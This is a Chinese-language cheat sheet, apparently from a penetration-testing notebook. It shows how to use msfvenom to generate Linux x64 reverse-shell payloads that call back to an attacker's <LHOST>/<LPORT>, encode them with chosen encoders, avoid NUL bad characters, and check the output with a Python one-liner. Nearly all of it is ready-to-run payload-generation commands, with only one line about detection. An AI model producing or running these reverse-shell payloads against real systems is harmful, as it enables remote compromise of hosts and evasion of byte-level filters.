# msfvenom 编码与 badchars（R-MSF-11）

- 服务：msfvenom 载荷生成（Metasploit Framework） ｜ 端口：—（载荷回连参数为 `<LHOST>`/`<LPORT>`） ｜ 动作：指定编码器与坏字符生成 raw 载荷并检查 NUL 字节 ｜ 工具：`msfvenom`、`python3` ｜ 适用系统与版本：Linux 攻击机（Kali Rolling）；msfvenom（Metasploit Framework 6.5.x，核对版本 6.5.7-dev） ｜ 前提：已有一条可用的原始载荷 ｜ 占位符：`<LHOST>`、`<LPORT>`、`<OUTFILE>` ｜ 证据状态：靶场实测

## 指定编码器与迭代

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -e x64/xor_dynamic -o <OUTFILE>`
条件：需要显式指定编码器生成 raw 载荷时使用；x64 平台可选编码器见 `msfvenom -l encoders`。
作用：`-e` 指定编码器，`-f raw` 输出纯机器码到 `<OUTFILE>`；`-i` 可指定迭代次数。

## 自动避开坏字符

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -b '\x00' -o <OUTFILE>`
条件：要求载荷中不出现指定字节时使用；未指定 `-e` 时 msfvenom 自动挑编码器。
作用：`-b '\x00'` 指定禁止出现的 NUL 字节，输出 raw 载荷到 `<OUTFILE>`。

## 坏字符实际检查

`python3 -c "import glob; [print(f, len(d), 'nul' if 0 in d else 'no-nul') for f in sorted(glob.glob('*.raw')) for d in [open(f,'rb').read()]]"`
条件：已生成若干 `.raw` 载荷，需要逐个确认是否含 NUL 字节时使用；不要只信命令输出。
作用：`glob('*.raw')` 遍历当前目录的 raw 文件，逐个读取字节并打印文件名、长度与 `nul`/`no-nul`。

## 编码器与载荷架构不匹配

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -e x86/shikata_ga_nai -o <OUTFILE>`
条件：用于验证跨架构编码器的行为；给 x64 载荷套 x86 编码器仍会生成，但结果不保证可用。
作用：`-e x86/shikata_ga_nai` 强制指定 x86 编码器，msfvenom 不阻止跨架构选择。

## 预期输出与失败分支

- 指定 `-e x64/xor_dynamic`：输出 `x64/xor_dynamic chosen with final size <n>`、`Payload size:` 与 `Saved as: <OUTFILE>`；编码不是压缩，体积比原始载荷大；`x64/xor_dynamic` 带动态密钥，能去 NULL 字节。
- 只给 `-b '\x00'`：输出 `x64/xor chosen with final size <n>` 与 `Payload size:`、`Saved as: <OUTFILE>`。
- 检查脚本逐行输出 `<文件名> <长度> nul` 或 `<文件名> <长度> no-nul`。
- `--smallest` 优先最小体积，生成结果仍可能含 NUL——指定 `-b` 时不要同时用 `--smallest` 还指望避开坏字符。
- 跨架构编码器只打印 `chosen with final size`，不报错；遇到这类结果应换同架构编码器或直接验证执行。
- 编码后仍含坏字符：换 `-e` 或用 `-b` 再跑编码器，并重新用脚本扫描。
- `chosen with final size` 但体积异常或架构不匹配：换对应架构编码器。

## 对应检测观测

- 编码改变字节特征但不消除行为特征；检测看内存权限与行为，不只看静态字节。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev）；许可 BSD。
